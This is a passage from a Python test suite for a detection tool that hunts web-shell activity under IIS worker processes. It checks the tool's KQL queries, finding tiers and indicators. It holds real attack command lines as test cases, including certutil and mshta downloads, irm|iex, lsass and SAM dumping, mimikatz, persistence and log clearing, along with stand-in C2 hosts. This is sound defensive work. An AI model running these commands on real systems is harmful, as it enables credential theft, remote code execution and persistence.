          [(f["tier"], f["what"]) for f in cms] == [(SEEN, ["w3wp.exe rewrote web script files it had written here before the window; a changed file "
                                                           "reads the same as a routine one"])])
    check("files: written only before the window makes no finding", not ff(dir="c:\\inetpub\\wwwroot\\old"))
    check("files: SEEN BEFORE's check speaks of files", [f["check"] for f in cms] == [CHECK_SEEN_FILE])
    check("files: a writer at depth 2: ASK, not compared", [(f["tier"], f["writer_depth"]) for f in ff(dir="c:\\inetpub\\wwwroot")] == [(ASK, 2)]
          and "not compared" in ff(dir="c:\\inetpub\\wwwroot")[0]["what"][0])
    # network
    fn = lambda **k: fnd(fs, subject="network", **k)
    known = fn(folder=SYS, depth=1, dev="s3")
    check("network: the established program, address by address: one never reached before is ASK, one reached before too is SEEN BEFORE",
          [(f["tier"], f["what"], sv(f).get("addresses"), sv(f).get("hosts")) for f in known] ==
          [(ASK, ["cmd.exe from c:\\windows\\system32, established on this site, reached 1 public address(es) it never reached before the window"],
            ["91.92.240.5"], ["fresh.example"]),
           (SEEN, ["cmd.exe from c:\\windows\\system32, established on this site, reached 1 public address(es) it also reached before the window"],
            ["91.92.240.1"], ["known.example"])])
    check("network: SEEN BEFORE's check speaks of addresses; each finding's first time", [f["check"] for f in known if f["tier"] == SEEN] == [CHECK_SEEN_NETWORK]
          and [sv(f).get("firsts") for f in known] == [{"network": T(12, 3)}, {"network": T0}])
    f25n = fn(dev="s25")
    check("network: a program established on another site of the server is not established on this one",
          [(f["tier"], f["what"]) for f in f25n] == [(ASK, ["cmd.exe from c:\\windows\\system32 reached 1 public address(es), and it never ran on this site "
                                                           "before the window, or first ran in the last days before it"])])
    check("network: the same program at depth 3: ASK, not compared", [(f["tier"], "not compared" in f["what"][0]) for f in fn(folder=SYS, depth=3)] == [(ASK, True)])
    check("network: the same program from another folder: ASK", [f["tier"] for f in fn(folder="c:\\temp")] == [ASK]
          and fn(folder="c:\\temp")[0]["check"] == "Ask the application's owner: does cmd.exe connect to the internet from this server?")
    check("network: a program not yet established connecting: ASK, saying it is not established",
          [(f["tier"], f["what"]) for f in fn(process="pdfgen.exe")] == [(ASK, ["pdfgen.exe from c:\\app\\bin reached 1 public address(es), and it never ran on this "
                                                                               "site before the window, or first ran in the last days before it"])])
    check("network: the worker's own new address: ASK, worker network", [f["tier"] for f in fn(kinds=["worker network"])] == [ASK])
    # rows_query: what a person runs to read the rows
    rq = f5.get("rows_query", "")
    check("rows_query (process): the chain, the devices, a minute either side, why each row, the rows with a why first",
          rq == 'DeviceProcessEvents\n| where TimeGenerated between (datetime(2026-11-10T11:59:00.000000Z) .. datetime(2026-11-10T12:01:00.000000Z))\n| where DeviceId in ("s5")\n'
          '| where FileName =~ "cmd.exe" and InitiatingProcessFileName =~ "w3wp.exe" and InitiatingProcessParentFileName =~ "svchost.exe"\n'
          '| extend Text = strcat(tolower(FileName), " ", tolower(ProcessCommandLine))\n'
          '| extend Why = case(Text contains "nemesiis" or Text contains "echo rce:", "marker",\n                    "")\n'
          '| project Why, ProcessCreationTime, DeviceName, FolderPath, ProcessCommandLine, AccountName, ProcessId, InitiatingProcessId, InitiatingProcessCommandLine\n'
          '| order by isempty(Why) asc, ProcessCreationTime asc')
    check("rows_query (process): a kind of command by its own pattern; only the finding's kinds",
          f'| extend Why = case(Text matches regex {hb.Q(hb.RX["discovery"])}, "discovery",\n                    "")\n' in f1.get("rows_query", "")
          and f'Text matches regex {hb.Q(hb.RX["dumping"])}, "credential dumping",\n' in f6.get("rows_query", ""))
    check("rows_query (process): no category kind, no why", "Why" not in f7.get("rows_query", "x Why") and f7.get("rows_query", "").endswith("| order by ProcessCreationTime asc"))
    check("rows_query (process): with a request at first run, the minute either side of that first run only",
          "| where TimeGenerated between (datetime(2026-11-10T11:59:00.000000Z) .. datetime(2026-11-10T12:01:00.000000Z))\n" in one(dev="s4", subject="process").get("rows_query", "")
          and sv(one(dev="s4", subject="process")).get("firsts") == {"request at first run": T0, "discovery": T0})
    check("rows_query (process): a narrowed query says so in its first line, and how to read the rest; one that is not narrowed has no such line",
          one(dev="s4", subject="process").get("rows_query", "").startswith("// From a minute before the earliest of these first runs to a minute after the latest. Widen the time filter to read what else the chain did.\nDeviceProcessEvents\n")
          and f7.get("rows_query", "").startswith("DeviceProcessEvents\n"))
    check("a server's first time of each kind", sv(f1).get("firsts") == {"request at first run": T0, "discovery": T0, "new program": T0})
    s2cmd = one(dev="s2", child="cmd.exe")
    check("elsewhere: the same chain's other findings, with their tier and servers",
          f1.get("elsewhere") == [{"id": s2cmd.get("id"), "tier": ASK, "servers": 1}] and s2cmd.get("elsewhere") == [{"id": f1.get("id"), "tier": STOP, "servers": 1}])
    rq = (ff(dir="c:\\inetpub\\wwwroot\\uploads") or [{}])[0].get("rows_query", "")
    check("rows_query (file): the folder and the writer, quoted", f'| where tolower(FolderPath) startswith {hb.Q("c:\\inetpub\\wwwroot\\uploads")} and InitiatingProcessFileName =~ "w3wp.exe"' in rq)
    rq = (fn(folder="c:\\temp") or [{}])[0].get("rows_query", "")
    check("rows_query (network): the process and public addresses", 'InitiatingProcessFileName =~ "cmd.exe"\n| where RemoteIPType == "Public"' in rq)
    ROWQ = {k: (fnd(fs, subject=k) or [{}])[0].get("rows_query", "") for k in ("process", "file", "network")}
    # rollup counts, before_window, indicators, steps
    g = s.get("steps", {}).get("got_in", {})
    check("got_in: findings per tier, and the servers behind them",
          [g.get(k) for k in ("stop_and_verify", "ask_the_owner", "seen_before")] == [sum(f["tier"] == t for f in fs) for t in (STOP, ASK, SEEN)]
          and g.get("findings") == len(fs) and g.get("servers_to_verify") == len({x["device_id"] for f in fs if f["tier"] == STOP for x in f["servers"]}))
    check("got_in: by kind", g.get("by_kind", {}).get("marker") == 1 and g.get("by_kind", {}).get("not compared") == 2)
    bw = s.get("steps", {}).get("before_window", {})
    check("before_window: the marker, the dumping and the named file seen before the window", [bw.get(k) for k in ("marker", "dumping", "named_file", "devices")] == [1, 1, 2, 4])
    ind = (js(od, f"behaviour_{PACK}_indicators.json") or {}).get("result") or {}
    ia, ih = ind.get("addresses") or {}, ind.get("hosts") or {}
    check("indicators: the addresses of findings not seen before, each naming its findings, not the known program's old address",
          isinstance(ia, dict) and sorted(ia) == ["45.137.21.9", "91.92.240.2", "91.92.240.3", "91.92.240.4", "91.92.240.5", "91.92.240.6"]
          and ia.get("45.137.21.9") == [fn(kinds=["worker network"])[0]["id"]] and ia.get("91.92.240.5") == [known[0]["id"]])
    check("tried: the most senders on one site", s.get("steps", {}).get("tried", {}).get("most_sources_on_one_site") == 3
          and "sources" not in s.get("steps", {}).get("tried", {}))
    check("indicators: hosts of chains not seen before and of network findings, never of one seen before, each naming its findings",
          isinstance(ih, dict) and set(ih) == {"evil.example:8080", "drop.example", "c2.example", "fresh.example"}
          and ih.get("evil.example:8080") == [one(dev="s10", subject="process").get("id")] and sv(one(dev="s10", subject="process")).get("hosts") == ["evil.example:8080"])
    check("the summary counts the indicators", s.get("derived_indicators", {}).get("addresses") == 6 and s.get("derived_indicators", {}).get("hosts") == 4)
    check("every step found something", all(s.get("steps", {}).get(k, {}).get("result") == "found something" for k in STEPS))
    check("stdout: the counts by tier", f"findings {len(fs)}: stop and verify {g.get('stop_and_verify')}, ask the owner {g.get('ask_the_owner')}, seen before {g.get('seen_before')}" in out)
    check("stdout: before_window's result is on it", "'before_window': 'found something'" in out)
    for name in (f"behaviour_{PACK}_findings.json", f"behaviour_{PACK}_indicators.json"):
        check(f"where.py resolves {name} to the workspace it came from",
              subprocess.run([sys.executable, "-I", TI + "/scripts/where.py", od, name], capture_output=True, text=True).stdout.count("Log Analytics workspace ws-a") >= 1)
    rec = js(od, f"behaviour_{PACK}_findings.json") or {}
    check("the findings read has a saved read's shape: kind derived, from existing reads, status 200",
          rec.get("kind") == "derived" and rec.get("http_status") == 200 and all(os.path.isfile(f"{od}/{x}") for x in rec.get("request", {}).get("from", [None])))
    reads = [json.load(open(f"{od}/{x}")) for x in os.listdir(od) if x.endswith(".json") and x.startswith("behaviour_")]
    check("no command line: no saved read has a ProcessCommandLine column",
          not any("ProcessCommandLine" in r for x in reads if isinstance(x.get("result"), list) for r in x["result"] if isinstance(r, dict)))

    # ---- 1b. every clause that matters, on the emitted text --------------------------------------------------------------
    q = {k: query(od, "ws-a", k) for k in COLS}
    CAPS = {"worker_chains": 20000, "worker_deep": 20000, "worker_baseline": 50000, "worker_files": 20000}
    for k in COLS:
        check(f"query {k}: run, and its last line takes one row more than its cap", q[k].rstrip().splitlines()[-1:] == [f"| take {CAPS.get(k, 5000) + 1}"])
    PARENT_IS_WORKER = "| where InitiatingProcessFileName in~ (WORKERS) or InitiatingProcessParentFileName in~ (WORKERS)\n"
    # no materialize(): its cache is capped per node, and a busy estate would abort the query
    TREE = ("let W = DeviceProcessEvents\n| where TimeGenerated >= datetime(2026-08-03)\n" + PARENT_IS_WORKER
            + "| extend Depth = iff(InitiatingProcessFileName in~ (WORKERS), 1, 2)\n"
            "| extend WorkerPid = iff(Depth == 1, InitiatingProcessId, InitiatingProcessParentId),\n"
            "         WorkerStart = iff(Depth == 1, InitiatingProcessCreationTime, InitiatingProcessParentCreationTime);\n"
            "let POOLS = W\n| where Depth == 1\n")
    for k in ("worker_chains", "worker_baseline", "worker_deep", "tree_files", "tree_network"):
        check(f"{k}: the tree, depth 1 under the worker and 2 under its child, the app pool from depth 1 only, no materialize", TREE in q[k])
    for k in ("worker_chains", "worker_baseline", "worker_files", "worker_deep", "tree_files", "tree_network"):
        check(f"{k}: the worker or the worker as parent", PARENT_IS_WORKER in q[k])
    check("worker_chains: in the window, compiles out of the rows",
          f"W\n| where ProcessCreationTime >= WINDOW\n| where {hb.COMPILED}\n| lookup kind=leftouter POOLS on DeviceId, WorkerPid, WorkerStart\n" in q["worker_chains"]
          and hb.COMPILED == f"not(FileName in~ (BENIGN) and tolower(FolderPath) matches regex {hb.Q(hb.SYSDIR)})")
    KEYS = ("let DEVS = W | distinct DeviceId;\nlet K = W\n| lookup kind=leftouter POOLS on DeviceId, WorkerPid, WorkerStart\n"
            "| project DeviceId, AppPool, WorkerSid, RootPid=ProcessId, RootStart=ProcessCreationTime, RootDepth=Depth;\n")
    JOIN = "on DeviceId, $left.RootPid == $right.InitiatingProcessParentId, $left.RootStart == $right.InitiatingProcessParentCreationTime"
    for k in ("worker_deep", "tree_files", "tree_network"):
        check(f"{k}: its keys are every process at depth 1-2, a root started before the window too, taken BEFORE compiles are left out", KEYS in q[k])
        check(f"{k}: joined on the parent's PID and creation time", JOIN in q[k])
    for k, head in (("worker_deep", "| join kind=inner (DeviceProcessEvents\n    | where TimeGenerated >= WINDOW\n    | where DeviceId in (DEVS)\n"),
                    ("tree_files", "| join kind=inner (DeviceFileEvents\n    | where TimeGenerated >= WINDOW\n    | where DeviceId in (DEVS)\n"),
                    ("tree_network", '| where TimeGenerated >= datetime(2026-08-03)\n| where DeviceId in (DEVS)\n| where RemoteIPType == "Public";')):
        check(f"{k}: the joined side is the window, on this estate's web servers only", head in q[k])
    for k in ("worker_chains", "worker_deep"):
        check(f"{k}: stacked with no per-process list and no sort, the marker and dumping rows first, then the earliest",
              "Times" not in q[k] and "sort by" not in q[k] and "\n| order by marker + dumping desc, First asc\n| take 20001" in q[k])
    check("worker_own_network: one row per server, its new addresses listed",
          "| summarize Count=sum(Count), First=min(First), Last=max(Last), NewAddresses=count(), Addresses=make_set(RemoteIP, 100),\n"
          "            Hosts=make_set_if(Host, isnotempty(Host), 20)\n  by DeviceId, DeviceName\n| order by First asc\n" in q["worker_own_network"])
    check("request_shape: one row per site, the senders counted, none listed",
          "Sources=dcount(cIP)\n  by Computer, sSiteName\n| order by First asc" in q["request_shape"])
    check("the URL host patterns are the settled ones", hb.URLHOST == URLHOST and hb.RHOST == RHOST
          and f"extract({hb.Q(RHOST)}, 1, tolower(RemoteUrl))" in q["tree_network"] and f"extract({hb.Q(RHOST)}, 1, tolower(RemoteUrl))" in q["worker_own_network"])
    check("worker_deep: compiles out of its rows, depth from the key's", f"    | where {hb.COMPILED}) {JOIN}\n| extend Depth = RootDepth + 2\n" in q["worker_deep"])
    check("tree_network: a depth-1 key's own connections on its PID and creation time",
          "(K | where RootDepth == 1 | join kind=inner N on DeviceId, $left.RootPid == $right.InitiatingProcessId, $left.RootStart == $right.InitiatingProcessCreationTime | extend Depth = 1)" in q["tree_network"])
    for k in ("tree_network", "worker_own_network"):
        check(f"{k}: public addresses only", '| where RemoteIPType == "Public"' in q[k])
    check("worker_own_network: only addresses first reached in the window", "\n| where First >= WINDOW\n" in q["worker_own_network"])
    wb = q["worker_baseline"]
    check("worker_baseline: before the window only, compiles out, each site by the app pool of its worker",
          f"W\n| where TimeGenerated < WINDOW + 1d\n| where ProcessCreationTime < WINDOW\n| where {hb.COMPILED}\n"
          "| lookup kind=leftouter POOLS on DeviceId, WorkerPid, WorkerStart\n| extend Grand" in wb and "\n  by DeviceId, AppPool, Grand, Parent, Child, Folder\n" in wb)
    tn = q["tree_network"]
    check("tree_network: connections from the look-back, each address counted before the window and kept only when reached in it",
          'let N = DeviceNetworkEvents\n| where TimeGenerated >= datetime(2026-08-03)\n| where DeviceId in (DEVS)\n| where RemoteIPType == "Public";' in tn
          and "| extend In = TimeGenerated >= WINDOW\n| summarize Before=countif(not(In)), Count=countif(In), First=minif(TimeGenerated, In), Last=maxif(TimeGenerated, In),\n"
              "            Actions=make_set_if(ActionType, In, 8), Ports=make_set_if(RemotePort, In, 10), Hosts=make_set_if(UrlHost, In and isnotempty(UrlHost), 5)\n"
              "  by DeviceId, DeviceName, AppPool, Depth, Process, Folder, RemoteIP\n| where Count > 0\n| order by First asc\n" in tn)
    check("worker_own_network: connections only, not every ActionType",
          '| where RemoteIPType == "Public"\n| where ActionType in ("ConnectionSuccess", "ConnectionRequest", "ConnectionFailed")\n' in q["worker_own_network"])
    KINDS = (f'| extend Kind = case(Full matches regex {hb.Q("(?i)" + FULL["artefact_regex"][0])}, "named by the threat",\n' + r'''                     Full contains @"\temporary asp.net files\" and (InitiatingProcessFileName in~ (WORKERS) or InitiatingProcessFileName in~ (BENIGN)), "",
                     Name matches regex @"\.(aspx|ashx|asmx|asp|cshtml|vbhtml|ascx|asax|master|svc|php|phtml|jsp|jspx|cfm)$", "web script",
                     Name in ("web.config", "applicationhost.config"), "web configuration",
                     Name matches regex @"\.(exe|dll|ps1|bat|cmd|vbs|js|hta|msi|b64)$", "program or script",
                     Name matches regex @"\.(dmp|mdmp)$", "memory dump",
                     Name matches regex @"\.(zip|7z|rar|cab|tar|gz|tgz)$", "archive",
                     "")
''')
    for k in ("worker_files", "tree_files"):
        check(f"{k}: compiled pages left out only when the worker or a compiler wrote them; dumps, archives, more web scripts", KINDS in q[k])
        check(f"{k}: a cut answer drops programs and archives first, then the latest",
              f'\n| order by Kind in ("program or script", "archive") asc, FirstIn asc\n| take {CAPS.get(k, 5000) + 1}' in q[k])
    for k in ("worker_chains", "worker_baseline", "worker_deep"):
        check(f"{k}: the chain keeps the program's folder",
              '| extend Folder = iff(Path endswith strcat(@"\\", Child), substring(Path, 0, strlen(Path) - strlen(Child) - 1), Path)\n' in q[k])
        check(f"{k}: each kind of command is counted with the very pattern the tests run",
              all(f"is_{c} = Text matches regex {hb.Q(rx.pattern)}" in q[k] for c, rx in hb.CATEGORIES.items())
              and 'is_marker = Text contains "nemesiis" or Text contains "echo rce:"' in q[k])
    for k, qq in q.items():
        # the worker's own command line is read only for its -ap (the app pool's name)
        check(f"{k}: no command line leaves the tenant (ProcessCommandLine only inside Text)",
              len(re.findall(r"(?<!Initiating)ProcessCommandLine", qq)) == qq.count('Text = strcat(Child, " ", tolower(ProcessCommandLine))')
              and qq.count("InitiatingProcessCommandLine") == qq.count("""AppPool = take_any(extract(@'-ap\\s+"([^"]+)"', 1, InitiatingProcessCommandLine))"""))
    check("worker_chains: a URL's host[:port] only", f"| extend UrlHost = extract({hb.Q(hb.URLHOST)}, 1, Text)" in q["worker_chains"])
    for k in ("worker_files", "tree_files"):
        check(f"{k}: created, modified or renamed only", '| where ActionType in ("FileCreated", "FileModified", "FileRenamed")' in q[k])
        check(f"{k}: a feed's artefact regex, case-insensitively, before compiled pages are left out",
              0 <= q[k].find(f'Full matches regex {hb.Q("(?i)" + FULL["artefact_regex"][0])}') < q[k].find("temporary asp.net files"))
    check("worker_files: the worker is depth 0, its child depth 1", "WriterDepth = iff(InitiatingProcessFileName in~ (WORKERS), 0, 1)" in q["worker_files"])
    check("worker_files: new files are names never written before the window", "NewFiles=countif(Before == 0 and InWindow > 0)" in q["worker_files"])
    check("look-back: 90 days before window_start, not the whole retention", "| where TimeGenerated >= datetime(2026-08-03)\n" in q["tree_coverage"])
    ro_ = q["request_origin"]
    check("request_origin: each first time, its host lowercased and its time as the service gave it",
          '\n  "s1", datetime(2026-11-10T12:00:00Z)' in ro_ and '\n  "web05", datetime(' in ro_ and '\n  "s4", datetime(' in ro_)
    check("request_origin: joined on the host and the hour, never the host alone",
          "| extend B = range(bin(T - 1h, 1h), bin(T + 1h, 1h), 1h)\n| mv-expand B to typeof(datetime);\n" in ro_
          and '| extend Host = tolower(tostring(split(Computer, ".")[0])), B = bin(TimeGenerated, 1h)\n| join kind=inner S on Host, B\n' in ro_)
    check("request_origin: a null TimeTaken is 0, and the interval holds either end of the request",
          "| extend Took = coalesce(TimeTaken, long(0)) * 1ms\n| where T between ((TimeGenerated - Took - 2s) .. (TimeGenerated + Took + 2s))" in ro_)
    proj = ro_[ro_.find("| project T"):]
    check("request_origin: no user agent projected, only whether there was one",
          'NoUserAgent=(isempty(csUserAgent) or csUserAgent == "-")' in proj and proj.count("csUserAgent") == 2)
    check("request_origin: the unshaped requests at one moment are one row with how many there were, each shaped one its own row, shaped first",
          '| extend One = iff(Shape, strcat(cIP, " ", csMethod, " ", scStatus, " ", tostring(TimeGenerated)), "")\n'
          "| summarize InFlight=count(), arg_min(TimeGenerated, sSiteName, cIP, csMethod, csUriStem, scStatus, TimeTaken, csUserAgent) by T, Host, Computer, Shape, One\n"
          "| project T, Host, Computer, sSiteName, Logged=TimeGenerated, cIP, csMethod, Shape, InFlight," in ro_ and "\n| order by Shape desc, T asc, Logged asc\n" in ro_)
    check("request_shape: a feed's request regex is matched case-insensitively", 'Uri matches regex "(?i)/windows/winsxs/[^?]*aspnet_webadmin"' in q["request_shape"])
    check("origin_elsewhere: the public senders, case-insensitively, never the proxy",
          '| where cIP in~ ("185.220.101.11", "185.220.101.4", "185.220.101.5", "185.220.101.6", "185.220.101.7", "185.220.101.8")' in q["origin_elsewhere"] and "10.0.0.5" not in q["origin_elsewhere"])

    # ---- 2. no window_start: nothing is compared, nothing SEEN BEFORE ---------------------------------------------------
    rc, out, od = run([r for r in R if "cid-ws-a" in r["when"]], access(("ws-a", ALL)), {"behaviours": {PACK: FULL}})
    fs, s = findings(od), summary(od)
    procs = [f for f in fs if f["subject"] == "process"]
    check("no window_start: exits 0", rc == 0 and "Traceback" not in out)
    check("no window_start: every chain is not compared and asked about, none SEEN BEFORE",
          procs and all("not compared" in f["kinds"] for f in procs) and SEEN not in {f["tier"] for f in fs})
    check("no window_start: nothing is STOP but the marker, dumping or a file the threat names",
          {f["kinds"][0] for f in fs if f["tier"] == STOP} == {"marker", "credential dumping", "named file"})
    check("no window_start: a shaped request at a first run is only a request to ask about",
          "request at first run" not in json.dumps([f["kinds"] for f in fs]) and "request" in one(dev="s1", subject="process").get("kinds", []))
    news = fnd(fs, subject="file", dir="c:\\inetpub\\wwwroot\\news")
    check("no window_start: the worker writing web scripts is asked about, not compared", [f["tier"] for f in news] == [ASK] and "not compared" in news[0]["what"][0])
    ups = fnd(fs, subject="file", dir="c:\\inetpub\\wwwroot\\uploads")
    check("no window_start: new file names are not called new without a file baseline", [f["tier"] for f in ups] == [ASK] and "not compared" in ups[0]["what"][0])
    check("no window_start: worker_baseline is not run, with that reason",
          s.get("workspaces", {}).get("ws-a", {}).get("not_run", {}).get("worker_baseline") == "no window_start in ioc.json: with none there is no before to compare with")
    check("no window_start: before_window is NOT ASSESSED", s.get("steps", {}).get("before_window", {}).get("result")
          == "NOT ASSESSED (not run: no window_start in ioc.json: with none there is no before to compare with)")
    check("no window_start: a server's baseline says why", one(dev="s3", subject="process").get("servers", [{}])[0].get("baseline") == "none: no window_start in ioc.json")

    # ---- 3. rollup: 30 servers, one app pool, the same new chain: one finding ------------------------------------------
    many = [f"d{n:02d}" for n in range(30)]
    rc, out, od = run([ans("tree_coverage", *[cov(d) for d in many + ["d30", "d31"]]),
                       ans("worker_chains", *[ch(d, "pdfgen.exe", folder="c:\\app", pool="Shop", first=T(12, 0, n)) for n, d in enumerate(many)],
                           ch("d30", "pdfgen.exe", folder="c:\\app", pool="Shop", first=T(12, 1), download=1),
                           # a new program on one server, an hour later: sorted before the one on thirty
                           ch("d31", "shell.exe", folder="c:\\app", pool="Shop", first=T(13)))],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    fs = findings(od)
    check("rollup: 30 servers with the same new chain in the same app pool are ONE finding of 30 servers; one more that also ran a download is its own",
          len(fs) == 3 and len(fs[2]["servers"]) == 30 and fs[2]["kinds"] == ["new program"] and fs[2]["app_pool"] == "Shop"
          and fs[0]["kinds"] == ["download", "new program"] and len(fs[0]["servers"]) == 1)
    check("sort: the same tier and kind, fewer servers first, though later", [f["child"] for f in fs] == ["pdfgen.exe", "shell.exe", "pdfgen.exe"])
    check("rollup: its rows_query names every server", all(f'"{d}"' in fs[2]["rows_query"] for d in many) if len(fs) == 3 else False)
    check("elsewhere: each names the other, with its server count",
          [f.get("elsewhere") for f in fs] == [[{"id": "F003", "tier": ASK, "servers": 30}], [], [{"id": "F001", "tier": ASK, "servers": 1}]])

    # ---- 3b. every kind of command in one chain: rows_query reads why each row, every pattern whole after the scan -----
    rc, out, od = run([ans("tree_coverage", cov("dk")), ans("worker_chains", ch("dk", "cmd.exe", **{c: 1 for c in CATS}))],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    fs = findings(od)
    rq = fs[0]["rows_query"] if fs else ""
    arms = ['Text contains "nemesiis" or Text contains "echo rce:", "marker"'] + [
        f'Text matches regex {hb.Q(hb.RX["dumping" if k == "credential dumping" else k])}, "{k}"'
        for k in ["credential dumping", "download", "account", "webshell", "persistence", "encoded", "access", "cleanup", "build", "bypass", "discovery"]]
    check("rows_query: one why per kind of command, in the findings' order", "| extend Why = case(" + ",\n                    ".join(arms) + ',\n                    "")\n' in rq)
    for k, v in hb.RX.items():
        check(f"the saved findings read holds the {k} pattern whole: the clear-text scan took no part of it", hb.Q(v) in rq)

    # ---- 4. an estate of 900 site-chain rows: exit 0, nothing partial -------------------------------------------------
    est = [f"e{n:02d}" for n in range(30)]
    rows = [ch(d, f"job{k:02d}.exe", folder="c:\\jobs", pool="Batch", first=T(12, k)) for d in est for k in range(30)]
    base = [bl(d, f"job{k:02d}.exe", 50, folder="c:\\jobs", pool="Batch") for d in est for k in range(30)]
    rc, out, od = run([ans("tree_coverage", *[cov(d) for d in est]), ans("worker_chains", *rows), ans("worker_baseline", *base)],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    fs = findings(od)
    check("estate: 900 site-chain rows exit 0 with nothing partial", rc == 0 and "PARTIAL" not in out and "Traceback" not in out)
    check("estate: 30 chains on 30 servers are 30 findings of 30 servers, each SEEN BEFORE",
          len(fs) == 30 and {len(f["servers"]) for f in fs} == {30} and {f["tier"] for f in fs} == {SEEN})

    # ---- 5. every category regex, on real command lines, both directions ----------------------------------------------
    def kinds_of(cmd):
        """What the tenant's countifs would say: each pattern on "<program> <command line>", lowercased."""
        prog = re.split(r"[\\/]", cmd.split()[0].strip("\"'"))[-1].lower()
        text = f"{prog if '.' in prog else prog + '.exe'} {cmd}".lower()
        return {c for c, rx in hb.CATEGORIES.items() if rx.search(text)}

    CASES = [("cmd /c whoami&echo RCE:&set /a 38240137-1", {"discovery"}),
             ("cmd.exe /c echo HG86a066f8 && whoami", {"discovery"}),
             ("certutil -urlcache -split -f http://203.0.113.9/a.exe a.exe", {"download"}),
             ("powershell -nop -w hidden -ep bypass -f C:\\ProgramData\\b\\p.ps1", {"bypass"}),
             ("cmd /c powershell -NoP -NonI -Exec Bypass -EncodedCommand dwBoAG8AYQBtAGkA", {"bypass", "encoded"}),
             ("powershell -e \"SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA\"", {"encoded"}),
             ("powershell \u2014ExecutionPolicy Unrestricted -f a.ps1", {"bypass"}),
             ("pwsh \u2015w hidden -c x", {"bypass"}),
             ("net user svc_backup x /add", {"account"}),
             ("net localgroup administrators svc_backup /add", {"account"}),
             ("net user /domain", {"discovery"}),
             ("nltest /domain_trusts", {"discovery"}),
             ("reg save hklm\\sam C:\\Windows\\Temp\\s.hiv", {"dumping"}),
             ('reg save "HKLM\\SAM" c:\\s', {"dumping"}),
             ("reg save hklm\\security", {"dumping"}),
             ("procdump -ma lsass.exe c:\\l.dmp", {"dumping", "access"}),
             ("procdump64.exe -accepteula -ma \"lsass.exe\" o.dmp", {"dumping", "access"}),
             ("rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).id l.dmp full", {"dumping", "access"}),
             ('mimikatz "sekurlsa::logonpasswords"', {"dumping"}),
             ("powershell -c Invoke-Mimikatz -DumpCreds", {"dumping"}),
             ("cmd /c x.exe \"lsadump::sam\"", {"dumping"}),
             ("rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\l.dmp full", {"access"}),
             ("rundll32 comsvcs.dll, #24 612 c:\\x.dmp full", {"access"}),
             ("findstr /s /i machineKey C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Config\\*.config", {"access"}),
             ("reg query HKLM\\SOFTWARE\\Microsoft\\ASP.NET\\4.0.30319.0\\AutoGenKeys", {"access"}),
             ("aspnet_regiis -pd connectionStrings -app /", {"access"}),
             ("vssadmin create shadow /for=c:", {"access"}),
             ('ntdsutil "ac i ntds" ifm', {"access"}),
             ("reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest /v UseLogonCredential /t REG_DWORD /d 1", {"access"}),
             ("cmd /c type c:\\inetpub\\wwwroot\\web.config", {"access"}),
             ("findstr /si password c:\\inetpub\\*.config", {"access"}),
             ("procdump -ma w3wp.exe c:\\x.dmp", {"access"}),
             ("schtasks /create /tn WinUpdate /tr C:\\ProgramData\\winsvc.exe /sc onstart /ru SYSTEM", {"persistence"}),
             ("sc create netsvc binPath= C:\\ProgramData\\netsvc.exe", {"persistence"}),
             ("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v u /d c:\\u.exe", {"persistence"}),
             ("mshta http://203.0.113.9:9099/inst.hta", {"download"}),
             ("powershell -c (New-Object Net.WebClient).DownloadString('http://x.example/a')", {"download"}),
             ("irm http://x/a.ps1|iex", {"download", "encoded"}),
             ("powershell \u2013enc dwBoAG8AYQBtAGkA", {"encoded"}),
             ("powershell -c $c=New-Object Net.Sockets.TCPClient('203.0.113.7',443)", {"encoded"}),
             ("powershell -c [Reflection.Assembly]::Load($b)", {"encoded"}),
             ("wevtutil cl Security", {"cleanup"}),
             ("powershell Clear-EventLog -LogName Security", {"cleanup"}),
             ("wmic os get caption", {"discovery"}),
             ("query user", {"discovery"}),
             ("arp -a", {"discovery"}),
             ("certutil -verifyctl -f -split http://x/a", {"download"}),
             ("msiexec /q /i http://x/a.msi", {"download"}),
             ("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll", {"download"}),
             ("New-LocalUser x", {"account"}),
             ("cmd /c echo ^<%@ Page %^> > c:\\inetpub\\wwwroot\\s.aspx", {"webshell"}),
             ("curl -o c:\\x.bin https://x/a", {"download"}),
             ("wget --output-document=a.exe https://x/a", {"download"}),
             ("C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\msbuild.exe x.xml", {"build"})]
    NOT = [("dotnet .\\Api.dll --hostname 0.0.0.0", "discovery"),
           ("C:\\App\\bin\\DownloadFileWorker.exe", "download"),
           ("curl.exe -X POST https://hooks.vendor.example/x -d @body.json", "download"),
           ("cmd /c run.bat & set /a n=1", "discovery"),
           ("reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "persistence"),
           ("cmd /c echo hi > c:\\inetpub\\wwwroot\\s.aspx.txt", "webshell"),
           ("powershell.exe -File C:\\App\\deploy.ps1 -e prod", "encoded"),
           ("powershell -NoProfile -File C:\\App\\run.ps1 -Environment production-east", "encoded"),
           # the reviewer's innocent ones: a hive below SYSTEM, a folder named after lsass, a dump of another process, an AV scan
           ("reg save hklm\\system\\currentcontrolset\\services\\w3svc b.hiv", "dumping"),
           ("procdump -ma 624 c:\\tools\\lsass-watch\\o.dmp", "dumping"),
           ("rundll32 comsvcs.dll, minidump 4012 o.dmp full", "dumping"),
           ('mpcmdrun -scan -file "d:\\uploads\\mimikatz.zip"', "dumping"),
           ('findstr /i "mimikatz sekurlsa" av.log', "dumping"),
           ("findstr /si machinekey web.config", "dumping"),
           ("vssadmin create shadow /for=c:", "dumping"),
           # RE2 reads \s as ASCII: a non-ASCII space is not where a command starts
           ("cmd /c\u00a0whoami", "discovery")]
    for c, want in CASES:
        check(f"category: {c!r} -> {sorted(want)}", want <= kinds_of(c))
    for c, cat in NOT:
        check(f"category: {c!r} is not {cat}", cat not in kinds_of(c))
    check("category: wkhtmltopdf.exe in.html out.pdf -> none", kinds_of("C:\\Tools\\wkhtmltopdf.exe in.html out.pdf") == set())
